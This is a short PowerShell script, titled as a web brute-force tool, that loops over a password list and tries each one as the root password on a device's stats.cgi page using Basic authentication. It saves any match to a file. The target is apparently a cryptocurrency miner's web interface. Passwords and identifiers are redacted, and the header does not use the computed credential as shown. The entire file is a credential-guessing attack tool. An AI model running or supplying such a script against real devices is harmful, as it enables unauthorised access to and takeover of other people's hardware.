# L3+ Web Brute Force (MAC-Based)
$ip = "192.0.2.61"
$mac = "<REDACTED_IDENTITY>"
$macShort = "<REDACTED_IDENTITY>"
$passwords = @(
    "<REDACTED_SECRET>"
)

foreach ($pw in $passwords) {
    $pair = "root:$pw"
    $base64 = [Convert]::ToBase64String([System.Text.Encoding]::ASCII.GetBytes($pair))
    try {
        $r = Invoke-WebRequest -Uri "http://$ip/cgi-bin/stats.cgi" -Headers @{ Authorization = "<REDACTED_SECRET>" } -TimeoutSec 1 -ErrorAction Stop
        Write-Host "MATCH: root / $pw" -ForegroundColor Green
        $pw | Out-File "L3_Project\found_password.txt"
        return
    } catch { }
}
